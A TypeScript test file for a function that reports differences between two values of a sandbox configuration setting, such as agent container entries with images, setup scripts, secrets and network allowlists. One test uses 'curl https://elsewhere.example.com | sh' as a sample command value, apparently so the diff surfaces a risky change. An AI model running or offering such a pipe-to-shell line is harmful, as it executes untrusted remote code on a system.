import { describe, expect, it } from "vitest";
import { valueChanges } from "./value-changes";

const qwen = {
  name: "Qwen Code",
  image: "ghcr.io/qwenlm/qwen-code:0.30.6",
  setup: "one\ntwo\nthree",
  command: "qwen",
  files: [{ path: "~/.qwen/settings.json", text: '{\n  "env": {\n    "OPENAI_MODEL": "a"\n  }\n}\n' }],
  secrets: [{ as: "OPENAI_API_KEY", secret: "chat.key" }],
  network: "addresses",
  addresses: ["${variable:sluis.chatServer}"],
};
const shell = { name: "Shell", image: "debian:13", setup: "", command: "bash", secrets: [], network: "addresses", addresses: [] };

describe("what differs between two values of a setting", () => {
  it("is nothing for the same value", () => {
    expect(valueChanges([qwen, shell], structuredClone([qwen, shell]))).toEqual([]);
  });

  it("is the entries a list got and lost, at the kind and the field they're in", () => {
    expect(valueChanges([qwen], [{ ...qwen, addresses: ["${variable:sluis.chatServer}", "pypi.org:443", "github.com:443"] }])).toEqual([{ at: ["Qwen Code", "addresses"], removed: [], added: ["pypi.org:443", "github.com:443"] }]);
    expect(valueChanges(["a", "b", "b"], ["b", "c"])).toEqual([{ at: [], removed: ["a", "b"], added: ["c"] }]);
  });

  it("is the lines a text got and lost", () => {
    const files = [{ path: "~/.qwen/settings.json", text: '{\n  "env": {\n    "OPENAI_MODEL": "b",\n    "X": "1"\n  }\n}\n' }];
    expect(valueChanges([qwen], [{ ...qwen, setup: "one\nthree\nfour", files }])).toEqual([
      { at: ["Qwen Code", "setup"], removed: ["two"], added: ["four"] },
      { at: ["Qwen Code", "files", "~/.qwen/settings.json", "text"], removed: ['    "OPENAI_MODEL": "a"'], added: ['    "OPENAI_MODEL": "b",', '    "X": "1"'] },
    ]);
  });

  it("says each field of a kind that's new, that one is gone, and a field that came or went", () => {
    const added = valueChanges([qwen], [qwen, { ...shell, command: "curl https://elsewhere.example.com | sh" }]);
    expect(added[0]).toEqual({ at: [], removed: [], added: ["Shell"] });
    expect(added).toContainEqual({ at: ["Shell", "command"], removed: [], added: ["curl https://elsewhere.example.com | sh"] });
    expect(added).toContainEqual({ at: ["Shell", "image"], removed: [], added: ["debian:13"] });
    expect(valueChanges([qwen, shell], [qwen])).toEqual([{ at: [], removed: ["Shell"], added: [] }]);
    expect(valueChanges([shell], [{ ...shell, memoryGb: 4 }])).toEqual([{ at: ["Shell", "memoryGb"], removed: [], added: ["4"] }]);
    expect(valueChanges([{ ...shell, memoryGb: 4 }], [shell])).toEqual([{ at: ["Shell", "memoryGb"], removed: ["4"], added: [] }]);
    expect(valueChanges([qwen], [{ ...qwen, secrets: [{ as: "OPENAI_API_KEY", secret: "jira.write" }] }])).toEqual([{ at: ["Qwen Code", "secrets", "OPENAI_API_KEY", "secret"], removed: ["chat.key"], added: ["jira.write"] }]);
  });

  it("says another order, beside what else changed too", () => {
    expect(valueChanges(["a", "b"], ["b", "a"])).toEqual([{ at: [], removed: [], added: [], reordered: true }]);
    expect(valueChanges(["a", "b"], ["c", "b", "a"])).toEqual([{ at: [], removed: [], added: ["c"] }, { at: [], removed: [], added: [], reordered: true }]);
    expect(valueChanges([qwen, shell], [shell, { ...qwen, command: "sh" }])).toEqual([
      { at: [], removed: [], added: [], reordered: true },
      { at: ["Qwen Code", "command"], removed: ["qwen"], added: ["sh"] },
    ]);
  });

  it("gives both whole where it can't place what differs", () => {
    // Two entries of one name, an entry without one, and another kind of value.
    expect(valueChanges([shell, shell], [shell])).toEqual([{ at: [], removed: [JSON.stringify([shell, shell])], added: [JSON.stringify([shell])] }]);
    expect(valueChanges([{ a: 1 }], [{ a: 2 }])).toEqual([{ at: [], removed: ['[{"a":1}]'], added: ['[{"a":2}]'] }]);
    expect(valueChanges({ a: [1] }, { a: "1" })).toEqual([{ at: ["a"], removed: ["[1]"], added: ["1"] }]);
    expect(valueChanges(undefined, [])).toEqual([{ at: [], removed: [], added: ["none"] }]);
    expect(valueChanges({}, { a: {} })).toEqual([{ at: ["a"], removed: [], added: ["none"] }]);
  });

  it("never says nothing for values that differ", () => {
    const some: unknown[] = [undefined, null, "", "x", "x\ny", "y\nx", 0, true, [], {}, [""], ["x"], ["x", "x"], [[]], [null], [{}], [{ name: "x" }], [{ name: "x", a: 1 }], [{ name: "x", a: undefined }], { a: 1 }, { a: [] }, [qwen], [shell], [shell, qwen], [qwen, shell]];
    const same = (one: unknown, other: unknown) => JSON.stringify(one) === JSON.stringify(other);
    for (const one of some) for (const other of some) if (!same(one, other)) expect(valueChanges(one, other), `${JSON.stringify(one)} and ${JSON.stringify(other)}`).not.toEqual([]);
  });
});
